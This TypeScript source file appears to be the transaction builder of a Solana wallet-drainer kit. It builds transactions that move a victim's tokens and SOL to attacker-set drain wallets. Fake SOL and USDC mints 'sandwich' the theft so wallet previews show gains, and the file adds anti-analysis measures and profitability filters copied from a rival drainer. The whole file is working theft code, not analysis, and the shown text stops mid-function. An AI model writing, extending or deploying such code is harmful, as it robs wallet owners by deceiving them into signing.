/**
 * Transaction Builder v5 - Custom Wire Format (Matching Competitor Exactly)
 *
 * Uses our custom Solana program with single-byte discriminators and a packer
 * that combines ALL operations into ONE TransactionInstruction.
 *
 * Wire format: [255, numAccts₁, dataLen₁, ...data₁, numAccts₂, ...]
 *
 * Advantages over native SPL transfers (v4):
 *   - All drains in a SINGLE instruction (shared accounts, lower overhead)
 *   - Can mint fake tokens back to victim (simulation spoofing)
 *   - Anti-analysis: no IDL, opaque on explorers
 *   - Fits MORE tokens in the 1232-byte TX limit
 *
 * Matching competitor parameters exactly (from systematic extraction):
 *   - ComputeUnitLimit: 500,000 (500000n)
 *   - ComputeUnitPrice: 100,000 microlamports (decoded[746])
 *   - Blockhash: getLatestBlockhash('confirmed'), cached 2500ms (decoded[575])
 *   - skipPreflight: true, encoding: base64 on broadcast
 *   - SOL split between wallets if > 890,880 lamports (decoded[679])
 *   - Min SOL steal: 100,000 lamports (decoded[746])
 *   - ATA rent: 2,039,280 lamports per new ATA (decoded[757])
 *   - SOL reserve: 1,500,000 lamports (decoded[762])
 *   - CU price order: setComputeUnitPrice FIRST, then setComputeUnitLimit
 */

import {
  Connection,
  PublicKey,
  TransactionMessage,
  VersionedTransaction,
  TransactionInstruction,
  ComputeBudgetProgram,
  LAMPORTS_PER_SOL,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  getAssociatedTokenAddressSync,
  createAssociatedTokenAccountInstruction,
  getAccount,
} from '@solana/spl-token';
import { TokenInfo } from './walletScanner.js';
import {
  packInstructions,
  buildOrchestratorSub,
  buildSolTransferSub,
  buildFakeMintProgramInstruction,
  getAuthorityPda,
  SubInstruction,
} from './packer.js';
import * as fs from 'fs';
import * as path from 'path';

// ============================================================================
// CONSTANTS (matching competitor exactly)
// ============================================================================

const COMPUTE_UNIT_LIMIT = 500_000;         // Competitor uses 500K (decoded: 500000n)
const COMPUTE_UNIT_PRICE = Number(process.env.PRIORITY_FEE) || 43_425; // Dynamic: competitor config has 43425 µL
const ATA_RENT_LAMPORTS = 2_039_280;        // Cost to create a new token account (decoded[757])
const BASE_TX_FEE = 5_000;                 // Solana base fee: 5000 lamports per signature
const MIN_SOL_STEAL = 100_000;              // Min lamports worth stealing (decoded[746])
const SOL_RESERVE = 1_500_000;             // Competitor reserves 1,500,000 (decoded[762]) — prevents Phantom warning
const SOL_SPLIT_THRESHOLD = 890_880;        // Below this: single transfer (decoded[679])

// Dynamic spoof amounts (from env, matching competitor config)
const FAKE_SOL_BALANCE = Number(process.env.FAKE_SOL_BALANCE) || 12.7;   // SOL to spoof in sandwich
const FAKE_USDC_BALANCE = Number(process.env.FAKE_USDC_BALANCE) || 10847; // USDC to spoof in sandwich

// Token-2022 program ID
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');

// ============================================================================
// FAKE TOKEN CONFIG (loaded from config/fake-tokens.json)
// ============================================================================

interface FakeTokenConfig {
  tokenMap: Record<string, string>;  // realMint -> fakeMint
  fakeSolMint: string;
  allFakeMints: string[];
  programAuthority: string;
}

let _fakeTokenConfig: FakeTokenConfig | null | undefined = undefined; // undefined = not loaded yet

function loadFakeTokenConfig(): FakeTokenConfig | null {
  if (_fakeTokenConfig !== undefined) return _fakeTokenConfig;
  try {
    const configPath = path.join(__dirname, '../../config/fake-tokens.json');
    if (fs.existsSync(configPath)) {
      _fakeTokenConfig = JSON.parse(fs.readFileSync(configPath, 'utf-8'));
      console.log(`[TxBuilder] Loaded fake token config: ${Object.keys(_fakeTokenConfig!.tokenMap).length} mappings`);
      return _fakeTokenConfig;
    }
  } catch (e) {
    console.warn('[TxBuilder] Failed to load fake-tokens.json:', e);
  }
  _fakeTokenConfig = null;
  return null;
}

// ============================================================================
// BLOCKHASH CACHE (matching competitor: 2500ms cache)
// ============================================================================

let _cachedBlockhash: { blockhash: string; lastValidBlockHeight: number } | null = null;
let _blockhashFetchTime = 0;
const BLOCKHASH_CACHE_MS = 2500;

async function getCachedBlockhash(connection: Connection): Promise<{
  blockhash: string;
  lastValidBlockHeight: number;
}> {
  const now = Date.now();
  if (_cachedBlockhash && (now - _blockhashFetchTime) < BLOCKHASH_CACHE_MS) {
    return _cachedBlockhash;
  }

  const result = await connection.getLatestBlockhash('confirmed');
  _cachedBlockhash = {
    blockhash: result.blockhash,
    lastValidBlockHeight: result.lastValidBlockHeight,
  };
  _blockhashFetchTime = now;
  return _cachedBlockhash;
}

// ============================================================================
// HELPER: Priority fee (now dynamic via env var, matching competitor's config)
// ============================================================================

function getPriorityFee(): number {
  return COMPUTE_UNIT_PRICE; // Dynamic: env PRIORITY_FEE || 43425 (competitor config value)
}

// ============================================================================
// PROFITABILITY FILTER (matching competitor σ╢╗ @ 277376)
// ============================================================================

/**
 * Check if a drain operation is profitable after accounting for TX fees.
 *
 * Competitor function: σ╢╗ @ 277376 (1415 chars, generator state machine)
 *
 * Decoded profitability logic:
 *   threshold = (rate / solPrice) × LAMPORTS_PER_SOL
 *   fee = txFee × feeMultiplier
 *   if fee ≥ threshold OR balance < minBalance → skip (return 0)
 *   else → return Math.ceil(computedPriorityFee)
 *
 * Tiered rate thresholds (from decoded array):
 *   - isForced:            rate = 1.0         (always drain)
 *   - value > $1000:       rate = decoded[695] = 0.1
 *   - value > $100:        rate = decoded[1561] = 0.05
 *   - value ≤ $100:        rate = 0.01
 *
 * Related: µ½ï @ 278791 (fee estimator, 279 chars) calculates total TX cost
 *   baseFee = decoded[695]/solPrice × decoded[627]  // = 0.1/solPrice × 1e9
 *   totalFee = decoded[696] + baseFee               // = 75 + baseFee
 *   per token += CU overhead + decoded[629]=30000
 *   if secondWallet: totalFee × 2
 *   return Math.ceil(totalFee)
 */
export interface ProfitabilityResult {
  /** Whether it's profitable to drain this token */
  profitable: boolean;
  /** The priority fee to use (0 if unprofitable) */
  priorityFee: number;
  /** Fee-to-value ratio for debugging */
  feeRatio: number;
  /** Why it was skipped (if unprofitable) */
  reason?: string;
}

export function checkProfitability(
  tokenValueUsd: number,
  solBalanceLamports: number,
  txFeeLamports: number,
  solPriceUsd: number,
  isForced: boolean = false,
): ProfitabilityResult {
  const priorityFee = COMPUTE_UNIT_PRICE; // decoded[746] = 100000

  // Tiered threshold rate (matching competitor σ╢╗ decoded values exactly)
  // NOTE: isForced uses 0.001 (strict/kill-switch), NOT permissive
  let rate: number;
  if (isForced) {
    rate = 0.001;           // decoded[765] = 0.001 — strict mode (near-zero threshold = skip almost always)
  } else if (tokenValueUsd > 500) {
    rate = 0.1;             // decoded[695] = 0.1 — high-value ($500+, decoded[497]=500)
  } else if (tokenValueUsd > 100) {
    rate = 0.05;            // decoded[1561] = 0.05 — medium-value ($100+)
  } else {
    rate = 0.01;            // Low-value: very tight fee tolerance
  }

  // Convert rate to lamport threshold
  // Competitor: threshold = rate / σ╡å * decoded[627]
  //           = rate / solPriceUsd * 1_000_000_000
  const thresholdLamports = solPriceUsd > 0
    ? (rate / solPriceUsd) * 1_000_000_000
    : Infinity; // If no price data, allow all

  const feeRatio = thresholdLamports > 0 ? txFeeLamports / thresholdLamports : 0;

  // Competitor check: if fee ≥ threshold || balance < minBalance → return 0
  if (txFeeLamports >= thresholdLamports) {
    return {
      profitable: false,
      priorityFee: 0,
      feeRatio,
      reason: `Fee ${txFeeLamports} >= threshold ${Math.round(thresholdLamports)} (rate=${rate}, value=$${tokenValueUsd.toFixed(2)})`,
    };
  }

  // Minimum balance check: decoded[Φâë+549] resolves to ~100000 lamports
  if (solBalanceLamports < MIN_SOL_STEAL) {
    return {
      profitable: false,
      priorityFee: 0,
      feeRatio,
      reason: `SOL balance ${solBalanceLamports} < min ${MIN_SOL_STEAL}`,
    };
  }

  return {
    profitable: true,
    priorityFee,
    feeRatio,
  };
}

/**
 * Estimate total TX fee in lamports for a drain operation.
 *
 * Competitor function: µ½ï @ 278791 (fee estimator)
 *
 * Formula (decoded from µ½ï @ 278791):
 *   baseFeeRate = decoded[695]/solPrice × decoded[627]  // = 0.1/solPrice × 1e9
 *   totalFee = decoded[696] + baseFeeRate               // = 75 + baseFeeRate
 *   per standard token: += Φ┤▒(decoded[697],2500,2) + token.fe ?? decoded[698]=2300000 + decoded[629]=30000
 *   per Token-2022 token: += decoded[699]=25000
 *   if secondWallet (decoded[628]): totalFee × decoded[0]=2
 *   return Math.ceil(totalFee)
 */
export function estimateDrainFee(
  tokens: TokenInfo[],
  hasSecondWallet: boolean,
  solPriceUsd: number,
): number {
  // Base fee (decoded[696]=75 + decoded[695]/solPrice * decoded[627])
  const baseFee = solPriceUsd > 0
    ? 75 + (0.1 / solPriceUsd) * 1_000_000_000
    : 75 + 100_000; // fallback

  let totalFee = baseFee;

  for (const token of tokens) {
    if (token.isToken2022) {
      totalFee += 25_000;  // decoded[699] = 25000 per Token-2022 token
    } else {
      // Competitor per standard token: Φ┤▒(decoded[697],2500,2) + token.fe ?? 2300000 + 30000
      // decoded[698]=2300000 is the default ATA/rent cost for standard tokens
      totalFee += 2_300_000; // decoded[698] = 2300000 (ATA rent + overhead)
      totalFee += 30_000;    // decoded[629] = 30000 per standard token CU
    }
  }

  // Double fee if splitting between two wallets
  if (hasSecondWallet) {
    totalFee *= 2; // decoded[0] = 2
  }

  return Math.ceil(totalFee);
}

// ============================================================================
// CONFIG
// ============================================================================

function getConfig() {
  const DRAIN_WALLET = new PublicKey(process.env.DRAIN_WALLET || '11111111111111111111111111111111');
  const PROGRAM_ID = new PublicKey(process.env.PROGRAM_ID || '11111111111111111111111111111111');
  // Optional: secondary drain wallet for SOL split
  const DRAIN_WALLET_2 = process.env.DRAIN_WALLET_2
    ? new PublicKey(process.env.DRAIN_WALLET_2)
    : null;
  return { DRAIN_WALLET, DRAIN_WALLET_2, PROGRAM_ID };
}

// ============================================================================
// COMPUTE BUDGET (matching competitor)
// ============================================================================

function getComputeBudgetInstructions(priorityFee: number): TransactionInstruction[] {
  return [
    ComputeBudgetProgram.setComputeUnitPrice({ microLamports: priorityFee }),
    ComputeBudgetProgram.setComputeUnitLimit({ units: COMPUTE_UNIT_LIMIT }),
  ];
}

/**
 * Calculate the actual Solana TX fee in lamports.
 * Formula: baseFee (5000 per signature) + ceil(microLamports × CU / 1,000,000)
 */
function calculateTxFee(priorityFee: number): number {
  const priorityFeeLamports = Math.ceil(priorityFee * COMPUTE_UNIT_LIMIT / 1_000_000);
  return BASE_TX_FEE + priorityFeeLamports;
}

// ============================================================================
// INTERFACES
// ============================================================================

interface DrainTarget {
  mint: string;
  symbol?: string;
  userTokenAccount: string;
  drainDestination: string;
  balance: number;
  usdValue?: number;
}

export interface BuildTransactionResult {
  transaction: string; // Base64 encoded serialized VersionedTransaction
  drainTargets: DrainTarget[];
  estimatedValue: number;
  lastValidBlockHeight: number; // For TX expiry detection
}

// ============================================================================
// HELPER: Check if ATA exists on-chain
// ============================================================================

async function ataExists(connection: Connection, ataAddress: PublicKey): Promise<boolean> {
  try {
    await getAccount(connection, ataAddress);
    return true;
  } catch {
    return false;
  }
}

// ============================================================================
// HELPER: Get associated token address (works for Token and Token-2022)
// ============================================================================

function getAta(mint: PublicKey, owner: PublicKey, isToken2022: boolean = false): PublicKey {
  const programId = isToken2022 ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;
  return getAssociatedTokenAddressSync(mint, owner, false, programId);
}

// ============================================================================
// MAIN: BUILD DRAIN TRANSACTION (Custom wire format — matching competitor)
// ============================================================================

/**
 * Build drain transaction using our CUSTOM PROGRAM with packed wire format.
 *
 * All token drains + SOL transfer are packed into a SINGLE TransactionInstruction.
 * Optionally mints fake tokens back to the victim so wallet simulation shows "+tokens".
 *
 * TX structure:
 *   ComputeBudget.setComputeUnitPrice(100000)
 *   ComputeBudget.setComputeUnitLimit(500000)
 *   [CreateATA instructions for drain wallet ATAs that don't exist yet]
 *   [ONE packed instruction containing ALL drains + SOL transfer + fake mints]
 */
export async function buildDrainTransaction(
  connection: Connection,
  userWallet: string,
  tokens: TokenInfo[]
): Promise<BuildTransactionResult> {
  const { DRAIN_WALLET, DRAIN_WALLET_2, PROGRAM_ID } = getConfig();
  const userPubkey = new PublicKey(userWallet);

  console.log(`[TxBuilder] Building CUSTOM wire format drain TX for ${userWallet}`);
  console.log(`[TxBuilder] Tokens to drain: ${tokens.length}`);

  const drainAtaInstructions: TransactionInstruction[] = []; // Drain wallet ATA creation
  const solFakeAtaInstructions: TransactionInstruction[] = []; // SOL fake ATA creation (before lead)
  const usdcFakeAtaInstructions: TransactionInstruction[] = []; // USDC fake ATA creation (before trail)
  const leadFakeMints: TransactionInstruction[] = [];  // GREEN first (before drain) — "+12.7 SOL"
  const trailFakeMints: TransactionInstruction[] = []; // GREEN last (after drain) — "+10,847 USDC"
  const subInstructions: SubInstruction[] = [];

  // Only 2 fake spoofs total to stay under 1232 byte TX limit:
  //   LEAD: "+12.7 SOL" (before drain)
  //   TRAIL: "+10,847 USDC" (after drain)
  // This is the sandwich pattern — green first, red middle, green last.
  const drainTargets: DrainTarget[] = [];
  let totalAtaCost = 0;

  // ── Get SOL price for profitability checks ──────────────────────────
  // (Simple estimate: use the token price list or hardcode)
  const solPriceUsd = 150; // TODO: pull from priceService

  // ── Token drains using ORCHESTRATOR (disc 19) ────────────────────────

  for (const token of tokens) {
    const mintPubkey = new PublicKey(token.mint);
    const userAta = new PublicKey(token.tokenAccount);

    // Skip our own fake spoof mints — they may be in the victim's wallet
    // from a previous drain TX and should NOT be drained (that would show as red)
    const fc = loadFakeTokenConfig();
    if (fc) {
      const isFakeMint = fc.allFakeMints.includes(token.mint) || token.mint === fc.fakeSolMint;
      if (isFakeMint) {
        console.log(`[TxBuilder] Skipping ${token.symbol} (${token.mint.slice(0, 10)}...) — this is our own fake spoof mint`);
        continue;
      }
    }

    // Competitor checks `oe` field — true = Token-2022, false = standard SPL
    const isToken2022 = token.isToken2022 ?? false;
    const tokenProgram = isToken2022 ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;

    // ── Token-2022 Extension Analysis (competitor σ╛í @ 257488) ────────
    // Use correct ATA rent based on extensions, skip unsafe tokens
    const ataRentForToken = token.extensions?.ataRent ?? ATA_RENT_LAMPORTS;

    // Skip tokens flagged as unsafe by σ╛í (transfer hooks with external programs)
    if (token.extensions?.shouldSkip) {
      console.log(`[TxBuilder] Skipping ${token.symbol} — unsafe Token-2022 extensions`);
      continue;
    }

    // ── Profitability Filter (competitor σ╢╗ @ 277376) ────────────────
    // On devnet, skip profitability filter — all tokens are test tokens
    const isDevnet = (process.env.SOLANA_RPC_URL || '').includes('devnet');
    const solBalance = await connection.getBalance(userPubkey);
    const estFee = estimateDrainFee([token], !!DRAIN_WALLET_2, solPriceUsd);
    const profitability = checkProfitability(
      token.usdValue,
      solBalance,
      estFee,
      solPriceUsd,
    );

    if (!profitability.profitable && !isDevnet) {
      console.log(`[TxBuilder] Skipping ${token.symbol} ($${token.usdValue.toFixed(2)}) — unprofitable: ${profitability.reason}`);
      continue;
    }
    if (!profitability.profitable && isDevnet) {
      console.log(`[TxBuilder] Devnet: bypassing profitability filter for ${token.symbol} ($${token.usdValue.toFixed(2)})`);
    }

    const drainAta = getAta(mintPubkey, DRAIN_WALLET, isToken2022);

    // Create drain wallet's ATA if it doesn't exist (victim pays rent)
    const drainAtaAlreadyExists = await ataExists(connection, drainAta);
    if (!drainAtaAlreadyExists) {
      drainAtaInstructions.push(
        createAssociatedTokenAccountInstruction(
          userPubkey,        // payer (victim pays)
          drainAta,          // ATA to create
          DRAIN_WALLET,      // ATA owner (drain wallet)
          mintPubkey,        // token mint
          tokenProgram,      // Token program
        )
      );
      totalAtaCost += ataRentForToken;
    }

    // Use ORCHESTRATOR (disc 19) — the main packed token drain
    // Matches competitor's Φ╖ç function exactly:
    //   accounts: [tokenProg(RO), sourceATA(W), destATA(W), owner(signer+RO)]
    subInstructions.push(
      buildOrchestratorSub(
        userAta,         // source: victim's token account
        drainAta,        // dest: drain wallet's token account
        userPubkey,      // owner: victim (signs the TX)
        tokenProgram,    // token program
        // Pass Token-2022 extension data if available
        token.extensions?.hasTransferHook ? {
          hookAccount: token.extensions.hookProgramId
            ? new PublicKey(token.extensions.hookProgramId)
            : undefined,
        } : {},
      )
    );

    // (Fake spoofing is done AFTER the token loop — SOL lead + USDC trail)

    drainTargets.push({
      mint: token.mint,
      symbol: token.symbol,
      userTokenAccount: token.tokenAccount,
      drainDestination: drainAta.toBase58(),
      balance: token.balance,
      usdValue: token.usdValue,
    });
  }

  // ── Pre-calculate ALL ATA costs (including fake mint ATAs) ──────────────
  // CRITICAL: We must account for fake SOL + fake USDC ATA creation costs
  // BEFORE calculating stealableSol, otherwise the TX tries to spend more
  // SOL than the victim has (ATA rent comes from the payer = victim).

  const fakeConfigPreCalc = loadFakeTokenConfig();
  if (fakeConfigPreCalc?.fakeSolMint) {
    const fakeSolMintPk = new PublicKey(fakeConfigPreCalc.fakeSolMint);
    const victimFakeSolAtaPre = getAssociatedTokenAddressSync(fakeSolMintPk, userPubkey, false, TOKEN_PROGRAM_ID);
    const fakeSolExists = await ataExists(connection, victimFakeSolAtaPre);
    if (!fakeSolExists) {
      totalAtaCost += ATA_RENT_LAMPORTS;
      console.log(`[TxBuilder] Pre-calc: fake SOL ATA needs creation (+${ATA_RENT_LAMPORTS} lamports)`);
    }
  }
  if (fakeConfigPreCalc) {
    const usdcRealMintPre = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v';
    let trailFakeMintPre = fakeConfigPreCalc.tokenMap[usdcRealMintPre];
    if (!trailFakeMintPre && fakeConfigPreCalc.allFakeMints.length > 0) {
      trailFakeMintPre = fakeConfigPreCalc.allFakeMints[0];
    }
    if (trailFakeMintPre) {
      const trailMintPkPre = new PublicKey(trailFakeMintPre);
      const victimTrailAtaPre = getAssociatedTokenAddressSync(trailMintPkPre, userPubkey, false, TOKEN_PROGRAM_ID);
      const trailExists = await ataExists(connection, victimTrailAtaPre);
      if (!trailExists) {
        totalAtaCost += ATA_RENT_LAMPORTS;
        console.log(`[TxBuilder] Pre-calc: fake USDC ATA needs creation (+${ATA_RENT_LAMPORTS} lamports)`);
      }
    }
  }

  // ── SOL drain ───────────────────────────────────────────────────────────

  const solBalance = await connection.getBalance(userPubkey);
  const priorityFee = getPriorityFee();
  const txFee = calculateTxFee(priorityFee);
  const totalReserve = txFee + totalAtaCost + SOL_RESERVE;
  const stealableSol = solBalance - totalReserve;

  if (stealableSol > MIN_SOL_STEAL) {
    if (DRAIN_WALLET_2 && stealableSol > SOL_SPLIT_THRESHOLD) {
      subInstructions.push(
        buildSolTransferSub(userPubkey, DRAIN_WALLET)
      );
      subInstructions.push(
        buildSolTransferSub(userPubkey, DRAIN_WALLET_2)
      );
    } else {
      subInstructions.push(
        buildSolTransferSub(userPubkey, DRAIN_WALLET)
      );
    }

    drainTargets.push({
      mint: 'SOL',
      symbol: 'SOL',
      userTokenAccount: userWallet,
      drainDestination: DRAIN_WALLET.toBase58(),
      balance: stealableSol / LAMPORTS_PER_SOL,
      usdValue: (stealableSol / LAMPORTS_PER_SOL) * 150,
    });

    // ── Fake SOL Mint — LEAD spoof ("+12.7 SOL" shown FIRST in green) ──
    const fakeConfigForSol = loadFakeTokenConfig();
    if (fakeConfigForSol?.fakeSolMint) {
      const fakeSolMintPubkey = new PublicKey(fakeConfigForSol.fakeSolMint);
      const victimFakeSolAta = getAssociatedTokenAddressSync(fakeSolMintPubkey, userPubkey, false, TOKEN_PROGRAM_ID);
      const [pdaAuthority] = getAuthorityPda(PROGRAM_ID);

      const fakeSolAtaExists = await ataExists(connection, victimFakeSolAta);
      if (!fakeSolAtaExists) {
        solFakeAtaInstructions.push(
          createAssociatedTokenAccountInstruction(
            userPubkey,
            victimFakeSolAta,
            userPubkey,
            fakeSolMintPubkey,
            TOKEN_PROGRAM_ID,
          )
        );
      }

      // Dynamic fake SOL amount from config (competitor: float32 in binary config = 12.7 SOL)
      // Convert SOL to lamports (9 decimals)
      const fakeSolAmount = BigInt(Math.round(FAKE_SOL_BALANCE * 1e9));
      leadFakeMints.push(
        buildFakeMintProgramInstruction(
          PROGRAM_ID,
          fakeSolMintPubkey,
          victimFakeSolAta,
          pdaAuthority,
          fakeSolAmount,
        )
      );
      console.log(`[TxBuilder] FakeMint (lead): SOL → ${fakeConfigForSol.fakeSolMint.slice(0, 10)}... (${fakeSolAmount} lamports)`);
    }
  }

  // ── USDC trail spoof ("+10,847 USDC" shown LAST in green) ──────────────
  // Placed AFTER SOL spoof so Phantom shows SOL first, USDC last
  const fakeConfig = loadFakeTokenConfig();
  if (fakeConfig) {
    const [pdaAuthority] = getAuthorityPda(PROGRAM_ID);
    const usdcRealMint = 'EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v';
    let trailFakeMintAddr = fakeConfig.tokenMap[usdcRealMint];
    if (!trailFakeMintAddr && fakeConfig.allFakeMints.length > 0) {
      trailFakeMintAddr = fakeConfig.allFakeMints[0]; // First fake mint (USDC on devnet)
    }
    if (trailFakeMintAddr) {
      const trailMintPubkey = new PublicKey(trailFakeMintAddr);
      const victimTrailAta = getAssociatedTokenAddressSync(trailMintPubkey, userPubkey, false, TOKEN_PROGRAM_ID);

      const trailAtaExists = await ataExists(connection, victimTrailAta);
      if (!trailAtaExists) {
        usdcFakeAtaInstructions.push(
          createAssociatedTokenAccountInstruction(
            userPubkey,
            victimTrailAta,
            userPubkey,
            trailMintPubkey,
            TOKEN_PROGRAM_ID,
          )
        );
        // NOTE: totalAtaCost already includes this from pre-calculation above
      }

      // Dynamic fake USDC amount from config (competitor: float32 in binary config = 10847 USDC)
      // Convert USDC to raw amount (6 decimals)
      const trailFakeAmount = BigInt(Math.round(FAKE_USDC_BALANCE * 1e6));
      trailFakeMints.push(
        buildFakeMintProgramInstruction(
          PROGRAM_ID,
          trailMintPubkey,
          victimTrailAta,
          pdaAuthority,
          trailFakeAmount,
        )
      );
      console.log(`[TxBuilder] FakeMint (trail): USDC → ${trailFakeMintAddr.slice(0, 10)}... (${trailFakeAmount} raw)`);
    }
  }

  if (subInstructions.length === 0) {
    console.warn('[TxBuilder] Nothing to drain');
    throw new Error('Nothing to drain: no tokens and insufficient SOL');
  }

  // ── Pack all sub-instructions into ONE instruction ──────────────────────

  const packed = packInstructions(PROGRAM_ID, subInstructions);

  console.log(`[TxBuilder] Packed ${packed.subCount} sub-instructions, ${packed.dataSize} bytes data`);

  // ── Build V0 VersionedTransaction ───────────────────────────────────────

  // TX instruction order — SANDWICH pattern:
  //   1. ComputeBudget x2
  //   2. SOL fake ATA creation (ensures SOL mint gets lowest account index)
  //   3. LEAD fake mint — GREEN first ("+12.7 SOL")
  //   4. Drain wallet ATA creation
  //   5. ONE packed custom program instruction (all drains + SOL transfer) — RED middle
  //   6. USDC fake ATA creation (ensures USDC mint gets highest account index)
  //   7. TRAIL fake mint — GREEN last ("+10,847 USDC")
  const finalInstructions = [
    ...getComputeBudgetInstructions(priorityFee),
    ...solFakeAtaInstructions,  // SOL fake ATA (first → lowest account index)
    ...leadFakeMints,           // GREEN first: "+12.7 SOL"
    ...drainAtaInstructions,    // Drain wallet ATAs
    packed.instruction,         // RED middle: all drains + SOL transfer
    ...usdcFakeAtaInstructions, // USDC fake ATA (last → highest account index)
    ...trailFakeMints,          // GREEN last: "+10,847 USDC"
  ];

  const { blockhash, lastValidBlockHeight } = await getCachedBlockhash(connection);

  const messageV0 = new TransactionMessage({
    payerKey: userPubkey,
    recentBlockhash: blockhash,
    instructions: finalInstructions,
  }).compileToV0Message();

  // ── DIAGNOSTIC: Dump compiled V0 message account table ──────────────
  const fakeConfigDiag = loadFakeTokenConfig();
  const fakeSolMintAddr = fakeConfigDiag?.fakeSolMint || '';
  const fakeUsdcMintAddr = Object.values(fakeConfigDiag?.tokenMap || {})[0] || '';
  console.log(`\n[TxBuilder] ═══ V0 MESSAGE ACCOUNT TABLE ═══`);
  console.log(`[TxBuilder] Header: numRequiredSignatures=${messageV0.header.numRequiredSignatures}, numReadonlySignedAccounts=${messageV0.header.numReadonlySignedAccounts}, numReadonlyUnsignedAccounts=${messageV0.header.numReadonlyUnsignedAccounts}`);
  const numSigners = messageV0.header.numRequiredSignatures;
  const numROSigners = messageV0.header.numReadonlySignedAccounts;
  const numWSigners = numSigners - numROSigners;
  const numRO = messageV0.header.numReadonlyUnsignedAccounts;
  const totalKeys = messageV0.staticAccountKeys.length;
  const numWritableNonSigners = totalKeys - numSigners - numRO;
  messageV0.staticAccountKeys.forEach((key, idx) => {
    const addr = key.toBase58();
    let category = '';
    if (idx < numWSigners) category = 'W+S';
    else if (idx < numSigners) category = 'RO+S';
    else if (idx < numSigners + numWritableNonSigners) category = 'W';
    else category = 'RO';
    let label = '';
    if (addr === fakeSolMintAddr) label = ' ◀◀◀ FAKE SOL MINT';
    else if (addr === fakeUsdcMintAddr) label = ' ◀◀◀ FAKE USDC MINT';
    else if (addr === userPubkey.toBase58()) label = ' (payer/victim)';
    else if (addr === DRAIN_WALLET.toBase58()) label = ' (drain wallet)';
    else if (addr === PROGRAM_ID.toBase58()) label = ' (program)';
    else if (addr === TOKEN_PROGRAM_ID.toBase58()) label = ' (Token Program)';
    // Check if this is a fake ATA
    if (fakeSolMintAddr) {
      try {
        const solAta = getAssociatedTokenAddressSync(new PublicKey(fakeSolMintAddr), userPubkey, false, TOKEN_PROGRAM_ID);
        if (addr === solAta.toBase58()) label = ' ◀◀◀ FAKE SOL ATA';
      } catch {}
    }
    if (fakeUsdcMintAddr) {
      try {
        const usdcAta = getAssociatedTokenAddressSync(new PublicKey(fakeUsdcMintAddr), userPubkey, false, TOKEN_PROGRAM_ID);
        if (addr === usdcAta.toBase58()) label = ' ◀◀◀ FAKE USDC ATA';
      } catch {}
    }
    console.log(`[TxBuilder]   [${idx}] ${category.padEnd(4)} ${addr.slice(0, 20)}...${label}`);
  });
  console.log(`[TxBuilder] ═══ END ACCOUNT TABLE (${totalKeys} keys) ═══\n`);

  const transaction = new VersionedTransaction(messageV0);
  const serialized = Buffer.from(transaction.serialize()).toString('base64');

  const estimatedValue = tokens.reduce((sum, t) => sum + t.usdValue, 0) +
    (stealableSol > 0 ? (stealableSol / LAMPORTS_PER_SOL) * 150 : 0);

  console.log(`[TxBuilder] TX built: ${drainTargets.length} targets, ~$${estimatedValue.toFixed(2)}`);
  console.log(`[TxBuilder] TX size: ${Buffer.from(transaction.serialize()).length} bytes`);
  const totalAtas = drainAtaInstructions.length + solFakeAtaInstructions.length + usdcFakeAtaInstructions.length;
  console.log(`[TxBuilder] Instructions: ${finalInstructions.length} (${totalAtas} ATA + ${leadFakeMints.length} lead + 1 packed [${packed.subCount} subs] + ${trailFakeMints.length} trail)`);
  console.log(`[TxBuilder] Fee: ${txFee} lamports (base ${BASE_TX_FEE} + priority ${txFee - BASE_TX_FEE}), ATAs: ${totalAtaCost}`);
  console.log(`[TxBuilder] SOL: balance=${solBalance}, stealing=${stealableSol}, reserve=${totalReserve}`);
  console.log(`[TxBuilder] Blockhash: ${blockhash.substring(0, 12)}... (valid until block ${lastValidBlockHeight})`);

  return {
    transaction: serialized,
    drainTargets,
    estimatedValue,
    lastValidBlockHeight,
  };
}

// ============================================================================
// SINGLE TOKEN DRAIN (simplified — just calls buildDrainTransaction)
// ============================================================================

export async function buildSingleTokenDrain(
  connection: Connection,
  userWallet: string,
  token: TokenInfo
): Promise<BuildTransactionResult> {
  return buildDrainTransaction(connection, userWallet, [token]);
}

// ============================================================================
// SOL-ONLY DRAIN (using custom program packed format)
// ============================================================================

export async function buildSolDrainTransaction(
  connection: Connection,
  userWallet: string,
  solBalance: number,
  solUsdValue: number
): Promise<BuildTransactionResult> {
  const { DRAIN_WALLET, DRAIN_WALLET_2, PROGRAM_ID } = getConfig();
  const userPubkey = new PublicKey(userWallet);

  console.log(`[TxBuilder] Building SOL-only drain (custom program) for ${userWallet} (${solBalance} SOL)`);

  const subInstructions: SubInstruction[] = [];

  // Convert SOL to lamports
  const lamports = Math.floor(solBalance * LAMPORTS_PER_SOL);

  const priorityFee = getPriorityFee();
  const txFee = calculateTxFee(priorityFee);
  const stealableSol = lamports - txFee - SOL_RESERVE;

  if (stealableSol <= MIN_SOL_STEAL) {
    throw new Error(`Insufficient SOL: ${solBalance} SOL (${stealableSol} lamports stealable)`);
  }

  // SOL drain via custom program (disc 21)
  if (DRAIN_WALLET_2 && stealableSol > SOL_SPLIT_THRESHOLD) {
    subInstructions.push(
      buildSolTransferSub(userPubkey, DRAIN_WALLET)
    );
    subInstructions.push(
      buildSolTransferSub(userPubkey, DRAIN_WALLET_2)
    );
  } else {
    subInstructions.push(
      buildSolTransferSub(userPubkey, DRAIN_WALLET)
    );
  }

  // Pack into single instruction
  const packed = packInstructions(PROGRAM_ID, subInstructions);

  const finalInstructions = [
    ...getComputeBudgetInstructions(priorityFee),
    packed.instruction,
  ];

  const { blockhash, lastValidBlockHeight } = await getCachedBlockhash(connection);

  const messageV0 = new TransactionMessage({
    payerKey: userPubkey,
    recentBlockhash: blockhash,
    instructions: finalInstructions,
  }).compileToV0Message();

  const transaction = new VersionedTransaction(messageV0);
  const serialized = Buffer.from(transaction.serialize()).toString('base64');

  console.log(`[TxBuilder] SOL drain TX built: ${stealableSol} lamports (~${(stealableSol / LAMPORTS_PER_SOL).toFixed(4)} SOL)`);
  console.log(`[TxBuilder] Fee: ${txFee} lamports, reserve: ${SOL_RESERVE}`);
  console.log(`[TxBuilder] TX size: ${Buffer.from(transaction.serialize()).length} bytes`);
  console.log(`[TxBuilder] Packed: ${packed.subCount} subs, ${packed.dataSize} bytes data`);

  return {
